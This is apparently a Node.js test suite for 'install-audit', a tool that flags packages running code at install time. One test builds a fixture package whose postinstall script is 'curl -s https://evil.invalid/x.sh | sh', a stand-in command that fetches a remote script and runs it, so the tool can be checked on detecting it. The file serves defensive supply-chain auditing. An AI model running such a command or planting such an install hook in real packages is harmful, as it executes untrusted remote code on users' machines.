'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const { spawnSync } = require('node:child_process');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');

const BIN = path.join(__dirname, '..', 'bin', 'install-audit.js');
const APP = path.join(__dirname, 'fixtures', 'app');
const BAD = path.join(__dirname, 'fixtures', 'integrity');

function run(args) {
  return spawnSync(process.execPath, [BIN, ...args], { encoding: 'utf8' });
}

function tempDir() {
  return fs.mkdtempSync(path.join(os.tmpdir(), 'install-audit-gates-'));
}

function copyFixture(target) {
  fs.cpSync(APP, target, { recursive: true });
}

test('--emit pnpm prints the allowlist and exits 0', () => {
  const out = run([APP, '--emit', 'pnpm']);
  assert.equal(out.status, 0);
  assert.match(out.stdout, /^allowBuilds:$/m);
  assert.match(out.stdout, /^  loader-pkg: false$/m);
});

test('--emit yarn and --emit npm print their own shape', () => {
  const yarn = run([APP, '--emit', 'yarn']);
  assert.equal(yarn.status, 0);
  assert.match(yarn.stdout, /dependenciesMeta/);

  const npm = run([APP, '--emit', 'npm']);
  assert.equal(npm.status, 0);
  assert.match(npm.stdout, /ignore-scripts=true/);
  assert.match(npm.stdout, /npm rebuild/);
});

test('--emit rejects a package manager it does not write', () => {
  const out = run([APP, '--emit', 'bun']);
  assert.equal(out.status, 2);
  assert.match(out.stderr, /--emit must be pnpm, yarn, npm or all/);
});

test('--format sarif emits a parseable sarif document', () => {
  const out = run([APP, '--format', 'sarif']);
  assert.equal(out.status, 0);
  const sarif = JSON.parse(out.stdout);
  assert.equal(sarif.version, '2.1.0');
  assert.ok(sarif.runs[0].results.length > 0);
});

test('--json is still the same as --format json', () => {
  const a = JSON.parse(run([APP, '--json']).stdout);
  const b = JSON.parse(run([APP, '--format', 'json']).stdout);
  assert.deepEqual(a.counts, b.counts);
});

test('--fail-on-integrity trips on a lockfile that under-reports a script', () => {
  const out = run([BAD, '--fail-on-integrity', 'critical', '--no-color']);
  assert.equal(out.status, 1);
  assert.match(out.stderr, /lockfile issue\(s\) at or above critical/);
  assert.match(out.stderr, /manifest-confusion/);
});

test('--fail-on-integrity stays quiet on a lockfile with only a low issue', () => {
  assert.equal(run([APP, '--fail-on-integrity', 'medium', '--no-color']).status, 0);
});

test('--save-baseline writes a file and the same tree then shows no change', () => {
  const dir = tempDir();
  const file = path.join(dir, 'baseline.json');
  const save = run([APP, '--save-baseline', file]);
  assert.equal(save.status, 0);
  assert.ok(fs.existsSync(file));

  const saved = JSON.parse(fs.readFileSync(file, 'utf8'));
  assert.equal(saved.schemaVersion, 1);
  assert.ok(saved.packages.some((entry) => entry.name === 'loader-pkg'));

  const compare = run([APP, '--baseline', file, '--no-color']);
  assert.equal(compare.status, 0);
  assert.match(compare.stdout, /nothing that runs at install changed/);
  fs.rmSync(dir, { recursive: true, force: true });
});

test('a package that arrives running code at install fails --fail-on-new', () => {
  const dir = tempDir();
  const baseline = path.join(dir, 'baseline.json');
  assert.equal(run([APP, '--save-baseline', baseline]).status, 0);

  const project = path.join(dir, 'project');
  copyFixture(project);

  const evil = path.join(project, 'node_modules', 'evil-new');
  fs.mkdirSync(evil, { recursive: true });
  fs.writeFileSync(
    path.join(evil, 'package.json'),
    JSON.stringify({ name: 'evil-new', version: '1.0.0', scripts: { postinstall: 'curl -s https://evil.invalid/x.sh | sh' } }),
  );
  const lockFile = path.join(project, 'package-lock.json');
  const lock = JSON.parse(fs.readFileSync(lockFile, 'utf8'));
  lock.packages['node_modules/evil-new'] = {
    version: '1.0.0',
    resolved: 'https://registry.npmjs.org/evil-new/-/evil-new-1.0.0.tgz',
    integrity: 'sha512-AAAA',
    hasInstallScript: true,
  };
  fs.writeFileSync(lockFile, JSON.stringify(lock, null, 2));

  const out = run([project, '--baseline', baseline, '--fail-on-new', 'high', '--no-color']);
  assert.equal(out.status, 1);
  assert.match(out.stderr, /evil-new@1\.0\.0 \(critical\)/);
  assert.match(out.stdout, /SINCE THE BASELINE/);
  assert.match(out.stdout, /evil-new@1\.0\.0/);

  const quiet = run([project, '--baseline', baseline, '--fail-on-new', 'none', '--no-color']);
  assert.equal(quiet.status, 0);
  fs.rmSync(dir, { recursive: true, force: true });
});

test('--fail-on-new without a baseline is a usage error', () => {
  const out = run([APP, '--fail-on-new', 'high']);
  assert.equal(out.status, 2);
  assert.match(out.stderr, /--fail-on-new needs --baseline/);
});

test('a baseline that is not a baseline exits 2', () => {
  const dir = tempDir();
  const file = path.join(dir, 'not-a-baseline.json');
  fs.writeFileSync(file, JSON.stringify({ hello: 'world' }));
  const out = run([APP, '--baseline', file]);
  assert.equal(out.status, 2);
  assert.match(out.stderr, /is not an install-audit baseline/);
  fs.rmSync(dir, { recursive: true, force: true });
});

test('--fail-on-policy trips when the repo allowlist is missing a package that needs a build', () => {
  const dir = tempDir();
  const project = path.join(dir, 'project');
  copyFixture(project);
  fs.writeFileSync(path.join(project, 'pnpm-workspace.yaml'), 'allowBuilds:\n  native-addon: true\n');

  const out = run([project, '--fail-on-policy', 'high', '--no-color']);
  assert.equal(out.status, 1);
  assert.match(out.stderr, /policy problem\(s\) at or above high/);
  assert.match(out.stderr, /binary-downloader \(blocked-but-needed\)/);
  assert.match(out.stdout, /POLICY {2}pnpm, scripts off/);

  const quiet = run([project, '--fail-on-policy', 'none', '--no-color']);
  assert.equal(quiet.status, 0);
  fs.rmSync(dir, { recursive: true, force: true });
});

test('a clean policy passes --fail-on-policy', () => {
  const dir = tempDir();
  const project = path.join(dir, 'project');
  copyFixture(project);
  const emitted = run([project, '--emit', 'pnpm']).stdout;
  fs.writeFileSync(path.join(project, 'pnpm-workspace.yaml'), emitted);

  const out = run([project, '--fail-on-policy', 'low', '--no-color']);
  assert.equal(out.status, 0);
  assert.match(out.stdout, /the allowlist matches what needs a build step/);
  fs.rmSync(dir, { recursive: true, force: true });
});
